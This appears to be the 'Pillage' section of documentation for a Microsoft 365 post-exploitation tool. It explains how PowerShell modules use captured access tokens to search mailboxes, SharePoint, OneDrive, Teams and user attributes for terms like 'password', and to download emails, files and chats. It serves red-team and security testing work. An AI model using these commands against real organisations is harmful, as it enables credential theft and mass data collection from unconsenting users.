# Pillage

#### Invoke-SearchMailbox
This module uses the Graph search API to search for specific terms in emails and allows the user to download them including attachments.
```
--OPTIONS--
Tokens         - Pass the $tokens global variable after authenticating to this parameter
SearchTerm     - The term you want to search for in the mailbox
MessageCount   - The amount of messages returned in the search results (default = 25)
OutFile        - File to output a list of emails to
PageResults    - Enables paging to page through results
```
```PowerShell
Invoke-SearchMailbox -Tokens $tokens -SearchTerm "password" -MessageCount 40
```

![Untitled](https://www.blackhillsinfosec.com/wp-content/uploads/2023/10/Untitled-10-1.png)

![Untitled](https://www.blackhillsinfosec.com/wp-content/uploads/2023/10/Untitled-11-1.png)


#### Invoke-SearchSharePointAndOneDrive
This module uses the Graph search API to search for specific terms in all SharePoint and OneDrive drives available to the logged in user. It prompts the user which files they want to download.
```
--OPTIONS--
Tokens         - Pass the $tokens global variable after authenticating to this parameter
SearchTerm     - The term you want to search for. This accepts KQL queries so you can use terms like "filetype", "content", and more.
ResultCount    - The amount of files returned in the search results (default = 25)
PageResults    - Using paging it will return all possible results for a search term
```
```PowerShell
Invoke-SearchSharePointAndOneDrive -Tokens $tokens -SearchTerm 'password AND filetype:xlsx'
```
![Untitled](https://www.blackhillsinfosec.com/wp-content/uploads/2023/10/Untitled-17-1.png)

You can use this short script to loop through the default_detectors.json file (Snaffler-like functionality)
```PowerShell
$folderName = "SharePointSearch-" + (Get-Date -Format 'yyyyMMddHHmmss')
New-Item -Path $folderName -ItemType Directory | Out-Null
$spout = "$folderName\interesting-files.csv"
$DetectorFile = ".\default_detectors.json"
$detectors = Get-Content $DetectorFile
$detector = $detectors |ConvertFrom-Json
foreach($detect in $detector.Detectors){Invoke-SearchSharePointAndOneDrive  -Tokens $tokens -SearchTerm $detect.SearchQuery -DetectorName $detect.DetectorName -PageResults -ResultCount 500 -ReportOnly -OutFile $spout -GraphRun}
```

![Untitled](https://www.blackhillsinfosec.com/wp-content/uploads/2023/10/Untitled-18-1.png)


#### Invoke-ImmersiveFileReader
Simple module to read a file with the immersive reader.
```
--OPTIONS--
Tokens           - Pass the $tokens global variable after authenticating to this parameter
SharePointDomain - The target SharePoint domain. e.g. targetcompany.sharepoint.com
DriveID          - The drive ID
FileID           - The ID of the file to open
```
```PowerShell
Invoke-ImmersiveFileReader -Tokens $tokens -SharePointDomain targetcompany.sharepoint.com -DriveID <drive ID> -FileID <FileID>
```

#### Invoke-SearchTeams
This module uses the Substrate search API to search for specific terms in Teams channels visible to the logged in user.
```
--OPTIONS--
Tokens         - Pass the $tokens global variable after authenticating to this parameter
SearchTerm     - The term you want to search for in Teams messages
ResultSize     - The amount of messages returned in the search results (default = 50)
OutFile        - File to output the results of the search to
```
```PowerShell
Invoke-SearchTeams -Tokens $tokens -SearchTerm "password" -ResultSize 100
```

![Untitled](https://www.blackhillsinfosec.com/wp-content/uploads/2023/10/Untitled-13-1.png)


#### Invoke-SearchUserAttributes
This module will query user attributes from the directory and search through them for a specific term.
```
--OPTIONS--
Tokens         - Pass the $tokens global variable after authenticating to this parameter
SearchTerm     - The term you want to search across user attributes
```
```PowerShell
Invoke-SearchUserAttributes -Tokens $tokens -SearchTerm "password"
```

![image](https://www.blackhillsinfosec.com/wp-content/uploads/2023/10/Untitled-16-1.png)


#### Get-Inbox
This module will pull the latest emails from the inbox of a particular user. NOTE: This is the module you want to use if you are reading mail from a shared mailbox.
```
--OPTIONS--
Tokens         - Pass the $tokens global variable after authenticating to this parameter
userid         - Email address of the mailbox you want to read
TotalMessages  - Default is 25, Max is 1000
OutFile        - File to output the results to
```
```PowerShell
Get-Inbox -Tokens $tokens -userid deckard@tyrellcorporation.io -TotalMessages 50 -OutFile emails.csv
```

![Untitled](https://www.blackhillsinfosec.com/wp-content/uploads/2023/10/Untitled-12-1.png)


#### Get-TeamsChat
This module downloads full Teams chat conversations. It will prompt to either download all conversations for a particular user or if you want to download individual conversations using a chat ID. This modules requires that you have a token scoped to Chat.ReadBasic, Chat.Read, or Chat.ReadWrite.
```
--OPTIONS--
Tokens         - Pass the $tokens global variable after authenticating to this parameter
```
```PowerShell
Get-TeamsChat -Tokens $tokens 
```
![image](https://www.blackhillsinfosec.com/wp-content/uploads/2023/10/Untitled-14-1.png)

![image](https://www.blackhillsinfosec.com/wp-content/uploads/2023/10/Untitled-15-1.png)

